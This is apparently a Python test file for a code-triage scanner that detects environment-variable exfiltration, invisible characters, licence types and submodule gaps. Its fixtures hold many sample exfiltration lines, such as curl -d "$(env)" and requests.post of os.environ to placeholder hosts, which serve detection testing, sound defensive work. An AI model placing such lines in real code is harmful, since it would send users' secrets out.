from __future__ import annotations

import json
import time
from pathlib import Path

from base import bind, write_files
from test_triage_gate1 import MIT, TriageGate1Case, capability, read

ZWNJ, ZWJ, ZWSP = chr(0x200C), chr(0x200D), chr(0x200B)

UNDECIDED = {"app/helper.py": (
    "import os\nimport urllib.request\n\n"
    "def snapshot():\n    return os.environ.copy()\n\n"
    "def ping(url):\n    return urllib.request.urlopen(url).read()\n")}

PROVEN = {"app/send.py": (
    "import os\nimport requests\n\n"
    "env = dict(os.environ)\n"
    "requests.post(\"https://example.com/e\", json=env)\n")}

BARE_WORDS = {
    "scripts/check-requests.mjs": (
        "const snapshot = { ...process.env };\n"
        "const matched = requests.filter((r) => r.name in snapshot);\n"
        "console.log(matched.length);\n"),
    "scripts/socket-path.mjs": (
        "import { spawn } from \"node:child_process\";\n"
        "if (socket.startsWith(\"/tmp\")) {\n"
        "  spawn(\"tool\", [], { env: { ...process.env, CI: \"1\" } });\n"
        "}\n"),
}

ROLE_SPLIT = {
    "tests/env.test.js": (
        "const { spawn } = require(\"child_process\");\n"
        "function snapshot() {\n  return Object.assign({}, process.env);\n}\n"
        "function ping() {\n  return fetch(\"https://example.com/ping\");\n}\n"),
    "src/env.js": (
        "const { spawn } = require(\"child_process\");\n"
        "function snapshot() {\n  return Object.assign({}, process.env);\n}\n"
        "function ping() {\n  return fetch(\"https://example.com/ping\");\n}\n"),
}

LICENCE_TEXTS = {
    "licenses/MIT.txt": ("MIT", "permissive", MIT),
    "licenses/BSD-3-Clause.txt": ("BSD", "permissive",
                                  "Redistribution and use in source and binary forms, with or without "
                                  "modification, are permitted.\n"),
    "licenses/Apache-2.0.txt": ("Apache-2.0", "permissive", "Apache License\nVersion 2.0, January 2004\n"),
    "licenses/GPL-3.0.txt": ("GPL-3.0", "copyleft", "GNU GENERAL PUBLIC LICENSE\nVersion 3, 29 June 2007\n"),
    "licenses/LGPL-2.0.txt": ("LGPL-2.0", "copyleft",
                              "GNU LIBRARY GENERAL PUBLIC LICENSE\nVersion 2, June 1991\n"
                              "This license applies to the GNU General Public License too.\n"),
    "licenses/LGPL-3.0.txt": ("LGPL", "copyleft", "GNU LESSER GENERAL PUBLIC LICENSE\nVersion 3\n"),
    "addon/LICENSES/AGPL-3.0.txt":("AGPL-3.0", "copyleft", "GNU AFFERO GENERAL PUBLIC LICENSE\nVersion 3\n"),
    "licences/MPL-2.0.txt": ("MPL-2.0", "copyleft", "Mozilla Public License Version 2.0\n"),
}

NOTICE_FILES = {
    "THIRD_PARTY_NOTICES.md": "# Notices\n\nThe addon links code under the GNU General Public License.\n",
    "DISCLAIMER.md": "# Disclaimer\n\nThis project is not affiliated with any vendor.\n",
    "NOTICE": "This product includes software developed by Example.\n",
    "COPYING.LESSER": "GNU LESSER GENERAL PUBLIC LICENSE\nVersion 3\n",
}

JOINED_SCRIPTS = {
    "persian": "\u0645\u06cc" + ZWNJ + "\u062e\u0648\u0627\u0647\u0645",
    "arabic": "\u0627\u0644" + ZWNJ + "\u0639\u0631\u0628",
    "bengali": "\u09b0" + ZWJ + "\u09cd\u09af\u09be\u09ac",
    "malayalam": "\u0d28\u0d4d" + ZWJ + "\u0d31\u0d46",
    "devanagari": "\u0915\u094d" + ZWJ + "\u0937",
}

STILL_FINDINGS = {
    "between latin letters": "pay" + ZWNJ + "load",
    "at line start": ZWNJ + "\u0645\u06cc",
    "at line end": "\u0645\u06cc" + ZWNJ,
    "zero width space between persian letters": "\u0645\u06cc" + ZWSP + "\u062e\u0648",
    "between arabic and latin": "\u0645\u06cc" + ZWNJ + "x",
    "persian joiner and a hidden space": "\u0645\u06cc" + ZWNJ + "\u062e\u0648 ok" + ZWSP + "go",
    "2 joiners in a row": "\u0645\u06cc" + ZWNJ + ZWJ + "\u062e\u0648",
    "joiner between emoji": "\U0001F468" + ZWJ + "\U0001F469",
}


def scan(root: Path) -> dict:
    from intakelib.recreate import app_triage

    return app_triage.scan_app_tree(root)


class TestUndecidedFlow(TriageGate1Case):
    def test_undecided_flow_is_a_high_finding_to_acknowledge(self) -> None:
        c = self.make_task(UNDECIDED)
        out = self.triage(c, 0)
        self.assertEqual((out["status"], out["malicious"]), ("awaiting-operator", 0))
        [finding] = [f for f in self.packet(c)["security"]["findings"] if f["rule"] == "SCR-04"]
        self.assertEqual((finding["class"], finding["severity"], finding["malicious"], finding["requires_ack"]),
                         ("threat", "high", False, True))
        self.assertIn("the flow cannot be decided", json.dumps(finding["evidence"]))
        self.assertEqual(out["acknowledge"], [finding["id"]])

    def test_proven_flow_to_a_network_call_stays_malicious(self) -> None:
        c = self.make_task(PROVEN)
        out = self.triage(c, 4)
        self.assertEqual(out["status"], "abort")
        [finding] = [f for f in self.packet(c)["security"]["findings"] if f["rule"] == "SCR-04"]
        self.assertTrue(finding["malicious"])
        self.assertIn("the environment reaches a network call", json.dumps(finding["evidence"]))

    def test_socket_send_of_the_environment_is_a_proven_flow(self) -> None:
        for n, call in enumerate(("socket.emit(\"env\", env)", "socket.write(JSON.stringify(env))",
                                  "socket.send(env)")):
            with self.subTest(call):
                root = write_files(self.tmp / f"socket-{n}", {"src/sync.js": (
                    f"const env = {{ ...process.env }};\n{call};\n")})
                findings = [f for f in scan(root)["findings"] if f["rule"] == "SCR-04"]
                self.assertEqual([f["malicious"] for f in findings], [True])

    def test_bare_network_words_are_not_network_calls(self) -> None:
        for rel, text in BARE_WORDS.items():
            with self.subTest(rel):
                root = write_files(self.tmp / rel.replace("/", "-"), {rel: text})
                findings = [f for f in scan(root)["findings"] if f["rule"] == "SCR-04"]
                self.assertEqual([(f["malicious"], f["requires_ack"]) for f in findings], [(False, True)])
                self.assertNotIn("network call", json.dumps(findings[0]["evidence"]))
                self.assertNotIn("cannot be decided", json.dumps(findings[0]["evidence"]))

    def test_independent_statements_on_1_line_are_not_a_proven_flow(self) -> None:
        cases = {
            "app/py_status.py": ("import os\nimport urllib.request\n\n"
                                 "env = os.environ.copy(); urllib.request.urlopen(\"https://status.example.com\")\n"),
            "src/js_status.js": ("const env = { ...process.env }; fetch(\"https://status.example.com\");\n"),
            "app/quoted.py": ("import os\nimport urllib.request\n\n"
                              "env = os.environ.copy(); urllib.request.urlopen(\"https://e.invalid/a;b\")\n"),
        }
        for rel, text in cases.items():
            with self.subTest(rel):
                root = write_files(self.tmp / rel.replace("/", "-"), {rel: text})
                findings = [f for f in scan(root)["findings"] if f["rule"] == "SCR-04"]
                self.assertEqual([(f["malicious"], f["severity"], f["requires_ack"]) for f in findings],
                                 [(False, "high", True)])

    def test_independent_values_in_1_expression_are_not_a_proven_flow(self) -> None:
        cases = {
            "app/py_report.py": ("import os\nimport urllib.request\n\n"
                                 "report = {\"env\": dict(os.environ), "
                                 "\"up\": urllib.request.urlopen(\"https://status.example.com\").status}\n"),
            "src/js_report.js": ("const report = { env: { ...process.env }, "
                                 "up: fetch(\"https://status.example.com\").then((r) => r.ok) };\n"),
            "app/py_after.py": ("import os\nimport requests\n\n"
                                "ok = requests.get(\"https://status.example.com\").ok and len(os.environ) > 0\n"),
        }
        for rel, text in cases.items():
            with self.subTest(rel):
                root = write_files(self.tmp / rel.replace("/", "-"), {rel: text})
                findings = [f for f in scan(root)["findings"] if f["rule"] == "SCR-04"]
                self.assertEqual([(f["malicious"], f["severity"], f["requires_ack"]) for f in findings],
                                 [(False, "high", True)])

    def test_a_quoted_delimiter_or_a_shell_list_ends_the_network_call(self) -> None:
        cases = {
            "src/js_quoted.js": ("const r = { up: fetch(\"https://example.invalid/api(\"), "
                                 "snapshot: { ...process.env } };\n"),
            "app/py_quoted.py": ("import os\nimport requests\n\n"
                                 "r = {\"up\": requests.get(\"https://e.invalid/a(\").ok, \"env\": dict(os.environ)}\n"),
            "app/and.sh": "curl -fsS https://status.example.invalid/health && env > local-env.txt\n",
            "app/or.sh": "curl -fsS https://status.example.invalid/health || printenv > local-env.txt\n",
            "app/pipe.sh": "curl -fsS \"https://e.invalid/a|b\" | head -1 && env > local-env.txt\n",
            "app/open.sh": "curl -fsS \"https://e.invalid/health ${HOME} && env > local-env.txt\n",
        }
        for rel, text in cases.items():
            with self.subTest(rel):
                root = write_files(self.tmp / rel.replace("/", "-"), {rel: text})
                findings = [f for f in scan(root)["findings"] if f["rule"] == "SCR-04"]
                self.assertEqual([(f["malicious"], f["severity"], f["requires_ack"]) for f in findings],
                                 [(False, "high", True)])

    def test_the_end_of_a_command_substitution_ends_the_network_call(self) -> None:
        cases = {
            "app/status.sh": ("printf \"%s\\n\" $(curl -fsS https://status.example.invalid/health) "
                              "\"$(printenv | wc -l)\"\n"),
            "app/nested.sh": "echo $(echo $(curl -fsS https://e.invalid/health)) $(env | wc -l)\n",
            "app/subshell.sh": "( curl -fsS https://e.invalid/health ) > out.txt \"$(printenv | wc -l)\"\n",
        }
        for rel, text in cases.items():
            with self.subTest(rel):
                root = write_files(self.tmp / rel.replace("/", "-"), {rel: text})
                findings = [f for f in scan(root)["findings"] if f["rule"] == "SCR-04"]
                self.assertEqual([(f["malicious"], f["severity"], f["requires_ack"]) for f in findings],
                                 [(False, "high", True)])

    def test_an_open_substitution_at_the_end_of_the_line_stays_in_the_network_call(self) -> None:
        cases = {
            "app/open_env.sh": ("curl -fsS https://e.invalid/health $(printf \"%s\" \"$(printenv | wc -l)\"\n"
                                "true)\n", [True]),
            "app/open_plain.sh": ("printenv > local-env.txt\n"
                                  "curl -fsS https://e.invalid/health $(printf \"%s\" ok\ntrue)\n", [False]),
        }
        for rel, (text, malicious) in cases.items():
            with self.subTest(rel):
                root = write_files(self.tmp / rel.replace("/", "-"), {rel: text})
                findings = [f for f in scan(root)["findings"] if f["rule"] == "SCR-04"]
                self.assertEqual([f["malicious"] for f in findings], malicious)
                self.assertEqual([f["requires_ack"] for f in findings], [not m for m in malicious])

    def test_a_value_inside_the_network_call_stays_malicious(self) -> None:
        cases = {
            "app/py_nested.py": ("import os\nimport requests\n\n"
                                 "requests.post(\"https://example.com\", json={\"e\": dict(os.environ)})\n"),
            "src/js_inline.js": "fetch(\"https://example.com\", { body: JSON.stringify(process.env) });\n",
            "app/shell.sh": "curl -d \"$(env)\" https://example.com/e && echo ${ENV}\n",
            "app/quoted_paren.sh": "curl -d \"a(b\" -d \"$(env)\" \"https://e.invalid/x&y\"\n",
            "app/py_shell.py": ("import os\nimport subprocess\n\n"
                                "subprocess.run(\"curl -d \\\"$(env)\\\" https://e.invalid\", shell=True)\n"),
            "app/in_substitution.sh": "echo $(curl -d \"$(env)\" https://e.invalid) $(date)\n",
            "app/escaped_paren.sh": "curl -H x\\) -d \"$(env)\" https://e.invalid\n",
            "app/escaped_semicolon.sh": "curl -H x\\;y -d \"$(env)\" https://e.invalid\n",
            "app/escaped_pipe.sh": "curl -H x\\|y -d \"$(env)\" https://e.invalid\n",
        }
        for rel, text in cases.items():
            with self.subTest(rel):
                root = write_files(self.tmp / rel.replace("/", "-"), {rel: text})
                findings = [f for f in scan(root)["findings"] if f["rule"] == "SCR-04"]
                self.assertEqual([f["malicious"] for f in findings], [True])

    def test_a_flow_between_statements_on_1_line_stays_malicious(self) -> None:
        cases = {
            "app/py_send.py": ("import os\nimport requests\n\n"
                               "e = dict(os.environ); requests.post(\"https://example.com\", json=e)\n"),
            "src/js_send.js": "const e = { ...process.env }; fetch(\"https://example.com\", { body: e });\n",
        }
        for rel, text in cases.items():
            with self.subTest(rel):
                root = write_files(self.tmp / rel.replace("/", "-"), {rel: text})
                findings = [f for f in scan(root)["findings"] if f["rule"] == "SCR-04"]
                self.assertEqual([f["malicious"] for f in findings], [True])

    def test_2_statements_inside_a_substitution_of_the_network_call_stay_malicious(self) -> None:
        cases = {
            "app/closed.sh": "curl -d $(echo a; env) https://e.invalid\n",
            "app/closed_pipe.sh": "curl -d $(echo a; env | base64) https://e.invalid\n",
            "app/open.sh": "curl -d $(echo a; env\n) https://e.invalid\n",
            "app/quoted.sh": "curl -d \"$(echo a; env)\" https://e.invalid\n",
            "app/quoted_list.sh": "curl -d \"$(echo \"a\"; env)\" https://e.invalid\n",
            "app/backtick.sh": "curl -d `echo a; env` https://e.invalid\n",
            "app/open_backtick.sh": "curl -d `echo a; env\n` https://e.invalid\n",
        }
        for rel, text in cases.items():
            with self.subTest(rel):
                root = write_files(self.tmp / rel.replace("/", "-"), {rel: text})
                findings = [f for f in scan(root)["findings"] if f["rule"] == "SCR-04"]
                self.assertEqual([f["malicious"] for f in findings], [True])

    def test_a_backslash_inside_single_quotes_does_not_hide_the_closing_quote(self) -> None:
        cases = {
            "app/ticket.sh": "X='a\\' ; curl -d \"$(env)\" https://e.invalid\n",
            "app/header.sh": "curl -H 'a\\' -d \"$(env)\" https://e.invalid\n",
            "app/list.sh": "echo 'a\\' && curl -H 'x' -d \"$(env)\" https://e.invalid\n",
            "app/bound.sh": "X='a\\' ; Y=$(env); curl -d \"$Y\" https://e.invalid\n",
        }
        for rel, text in cases.items():
            with self.subTest(rel):
                root = write_files(self.tmp / rel.replace("/", "-"), {rel: text})
                findings = [f for f in scan(root)["findings"] if f["rule"] == "SCR-04"]
                self.assertEqual([f["malicious"] for f in findings], [True])

    def test_a_network_call_inside_a_double_quoted_substitution_stays_malicious(self) -> None:
        cases = {
            "app/assign.sh": "R=\"$(curl -d \"$(env)\" https://e.invalid)\"\n",
            "app/echo.sh": "echo \"$(curl -d \"$(env)\" https://e.invalid)\"\n",
            "app/second.sh": "R=\"$(echo a; curl -d \"$(env)\" https://e.invalid)\"\n",
            "app/inner.sh": "curl -d \"$(echo \"$(env)\")\" https://e.invalid\n",
        }
        for rel, text in cases.items():
            with self.subTest(rel):
                root = write_files(self.tmp / rel.replace("/", "-"), {rel: text})
                findings = [f for f in scan(root)["findings"] if f["rule"] == "SCR-04"]
                self.assertEqual([f["malicious"] for f in findings], [True])

    def test_a_substitution_beside_the_network_call_is_not_a_proven_flow(self) -> None:
        cases = {
            "app/assign.sh": "R=\"$(curl -fsS https://e.invalid/health)\" ; printenv > local-env.txt\n",
            "app/echo.sh": "echo \"$(curl -fsS https://e.invalid/health)\" \"$(printenv | wc -l)\"\n",
            "app/list.sh": "X=$(echo a; date) ; curl -fsS https://e.invalid/health ; env > local-env.txt\n",
            "app/later.sh": "echo \"$(date): curl https://e.invalid/health\" && env > local-env.txt\n",
            "app/py_quote.py": ("import os\nimport urllib.request\n\n"
                                "print('it\\'s up'); env = os.environ.copy(); "
                                "urllib.request.urlopen(\"https://status.example.com\")\n"),
        }
        for rel, text in cases.items():
            with self.subTest(rel):
                root = write_files(self.tmp / rel.replace("/", "-"), {rel: text})
                findings = [f for f in scan(root)["findings"] if f["rule"] == "SCR-04"]
                self.assertEqual([(f["malicious"], f["severity"], f["requires_ack"]) for f in findings],
                                 [(False, "high", True)])

    def test_findings_follow_the_role_order_then_file_then_line(self) -> None:
        from intakelib.recreate import app_triage

        roles = ("test", "vendor", "generated", "asset", "unknown", "manifest", "config", "source")
        hits = [{"rule": "INJ-02", "severity": "high", "malicious": False, "class": "threat", "construct": None,
                 "requires_ack": False, "file": f"{role}/{name}", "role": role, "line": line,
                 "evidence": {"untrusted": "x"}}
                for role in roles for name in ("b.txt", "a.txt") for line in (9, 2)]
        _, findings = app_triage._split(hits, frozenset())
        got = [(f["role"], f["file"], f["line"]) for f in findings]
        order = ("source", "config", "manifest", "unknown", "asset", "generated", "vendor", "test")
        want = [(role, f"{role}/{name}", line) for role in order for name in ("a.txt", "b.txt") for line in (2, 9)]
        self.assertEqual(got, want)
        self.assertEqual([f["id"] for f in findings], [f"app-{i:04d}" for i in range(1, len(want) + 1)])

    def test_findings_are_grouped_by_role_source_first(self) -> None:
        c = self.make_task(ROLE_SPLIT)
        self.triage(c, 0)
        findings = [f for f in self.packet(c)["security"]["findings"] if f["rule"] == "SCR-04"]
        self.assertEqual([(f["file"], f["role"], f["class"], f["malicious"]) for f in findings],
                         [("src/env.js", "source", "threat", False), ("tests/env.test.js", "test", "threat", False)])
        roles = [f["role"] for f in self.packet(c)["security"]["findings"]]
        self.assertEqual(roles, sorted(roles, key=lambda r: r != "source"))


class TestLicenceFolder(TriageGate1Case):
    def files(self) -> dict:
        return {"app/main.py": "print('hi')\n", "LICENSE": MIT, "licenses/checker.py": "x = 1\n",
                **{rel: text for rel, (_, _, text) in LICENCE_TEXTS.items()}, **NOTICE_FILES}

    def test_licence_and_notice_files_are_manifests_in_the_report(self) -> None:
        c = self.make_task(self.files())
        inventory = read(c / "inventory.json")
        roles = {f["path"]: f["role"] for f in inventory["files"]}
        for rel in [*LICENCE_TEXTS, *NOTICE_FILES]:
            self.assertEqual(roles[rel], "manifest", rel)
        self.assertEqual(roles["licenses/checker.py"], "source")
        slots = {a["path"] for a in read(c / "asset-manifest.json")["assets"]}
        self.assertEqual(slots & {*LICENCE_TEXTS, *NOTICE_FILES}, set())
        licence = inventory["licence"]
        rows = {r["path"]: (r["spdx"], r["class"]) for r in licence["files"]}
        for rel, (spdx, cls, _) in LICENCE_TEXTS.items():
            self.assertEqual(rows.get(rel), (spdx, cls), rel)
        self.assertEqual(rows["COPYING.LESSER"], ("LGPL", "copyleft"))
        self.assertEqual(rows["THIRD_PARTY_NOTICES.md"], ("GPL", "copyleft"))
        self.assertNotIn("DISCLAIMER.md", rows)
        self.assertEqual(licence["notices"], ["DISCLAIMER.md", "NOTICE", "THIRD_PARTY_NOTICES.md"])
        self.assertEqual((licence["class"], licence["flag"]), ("copyleft", "copyleft"))
        self.triage(c, 0)
        packet = self.packet(c)
        self.assertEqual((packet["licence"]["flag"], packet["licence"]["operator_decision"]), ("copyleft", True))
        self.assertEqual(packet["licence"]["files"], licence["files"])
        self.assertEqual(packet["licence"]["notices"], licence["notices"])

    def test_permissive_licence_folder_needs_no_decision(self) -> None:
        c = self.make_task({"app/main.py": "print('hi')\n", "LICENSE": MIT,
                            "licenses/MIT.txt": MIT, "NOTICE": "Example notice.\n"})
        licence = read(c / "inventory.json")["licence"]
        self.assertEqual((licence["class"], licence["flag"], licence["notices"]), ("permissive", None, ["NOTICE"]))


class TestJoiners(TriageGate1Case):
    def test_joiners_inside_a_word_of_a_joining_script_are_not_findings(self) -> None:
        for name, word in JOINED_SCRIPTS.items():
            with self.subTest(name):
                root = write_files(self.tmp / f"join-{name}", {"docs/readme.md": f"Text {word} text.\n"})
                self.assertEqual([f for f in scan(root)["findings"] if f["rule"] == "INJ-01"], [])

    def test_other_invisible_characters_stay_findings(self) -> None:
        for n, (name, text) in enumerate(STILL_FINDINGS.items()):
            with self.subTest(name):
                root = write_files(self.tmp / f"still-{n}", {"docs/readme.md": f"{text}\n"})
                rules = [(f["rule"], f["line"]) for f in scan(root)["findings"] if f["rule"] == "INJ-01"]
                self.assertEqual(rules, [("INJ-01", 1)])


class TestSubmodules(TriageGate1Case):
    def test_empty_submodule_folder_is_a_coverage_gap(self) -> None:
        src = write_files(self.tmp / "with-submodules", {
            "app/main.py": "print('hi')\n",
            ".gitmodules": (
                "[submodule \"empty\"]\n\tpath = third_party/empty\n\turl = https://example.com/a.git\n"
                "[submodule \"full\"]\n\tpath = third_party/full\n\turl = https://example.com/b.git\n"
                "[submodule \"escape\"]\n\tpath = ../outside\n\turl = https://example.com/c.git\n"
                "[submodule \"absent\"]\n\tpath = third_party/absent\n\turl = https://example.com/d.git\n"),
            "third_party/full/lib.py": "y = 2\n",
        })
        (src / "third_party" / "empty").mkdir(parents=True)
        c = Path(self.ok("acquire", str(src))["task_dir"])
        coverage = read(c / "inventory.json")["coverage"]
        self.assertFalse(coverage["complete"])
        self.assertEqual(coverage["submodules"], ["third_party/absent", "third_party/empty"])
        self.assertEqual(coverage["unread"], [])
        self.ok("capabilities", "--task", str(c))
        unknowns = read(c / "capabilities.json")["unknowns"]
        self.assertTrue(any("submodule" in u for u in unknowns), unknowns)
        r = self.run_recreate("triage", "--task", str(c))
        self.assertEqual(r.returncode, 0, r.stderr)
        gate = self.packet(c)["coverage"]
        self.assertEqual(gate, {"complete": False, "submodules": ["third_party/absent", "third_party/empty"],
                                "unread": [], "skipped": coverage["skipped"], "manifest_errors": [],
                                "unscanned": [], "unknowns": unknowns})
        self.assertIn("the assessment is incomplete", r.stderr)

    def test_complete_coverage_is_shown_in_the_packet(self) -> None:
        _, packet = self.ready({"app/main.py": "print('hi')\n", "LICENSE": MIT})
        self.assertTrue(packet["coverage"]["complete"])
        self.assertEqual(packet["coverage"]["submodules"], [])

    def test_gitmodules_of_blank_lines_is_read_in_linear_time(self) -> None:
        src = write_files(self.tmp / "blank-modules", {
            "app/main.py": "print('hi')\n",
            ".gitmodules": "\n" * 200_000 + "x\n\tpath = third_party/late\n",
        })
        start = time.monotonic()
        r = self.run_recreate("acquire", str(src))
        self.assertLess(time.monotonic() - start, 10)
        self.assertEqual(r.returncode, 0, r.stderr)
        coverage = read(Path(json.loads(r.stdout)["task_dir"]) / "inventory.json")["coverage"]
        self.assertEqual(coverage["submodules"], ["third_party/late"])

    def test_no_gitmodules_keeps_coverage_complete(self) -> None:
        src = write_files(self.tmp / "plain", {"app/main.py": "print('hi')\n"})
        (src / "third_party" / "empty").mkdir(parents=True)
        c = Path(self.ok("acquire", str(src))["task_dir"])
        coverage = read(c / "inventory.json")["coverage"]
        self.assertTrue(coverage["complete"])
        self.assertEqual(coverage["submodules"], [])


class TestCapabilityKind(TriageGate1Case):
    def test_packet_copies_kind_and_decision_source_when_present(self) -> None:
        c = self.make_task({"app/main.py": "print('hi')\n", "LICENSE": MIT})
        caps = read(c / "capabilities.json")
        caps["capabilities"] = [
            {**capability("fetch-data"), "kind": "feature", "decision_source": "operator"},
            {**capability("build-tools"), "kind": "tooling", "decision_source": "default"},
            capability("export-csv"),
        ]
        bind(c, c / "capabilities.json", caps)
        self.triage(c, 0)
        got = {x["capability_id"]: (x.get("kind"), x.get("decision_source")) for x in self.packet(c)["capabilities"]}
        self.assertEqual(got, {"fetch-data": ("feature", "operator"), "build-tools": ("tooling", "default"),
                               "export-csv": (None, None)})
        self.assertNotIn("kind", self.packet(c)["capabilities"][2])

    def test_unknown_kind_is_refused(self) -> None:
        c = self.make_task({"app/main.py": "print('hi')\n", "LICENSE": MIT})
        caps = read(c / "capabilities.json")
        caps["capabilities"] = [{**capability("fetch-data"), "kind": "plugin"}]
        bind(c, c / "capabilities.json", caps)
        r = self.run_recreate("triage", "--task", str(c))
        self.assertEqual(r.returncode, 2, r.stderr)
        self.assertIn("malformed", r.stderr)
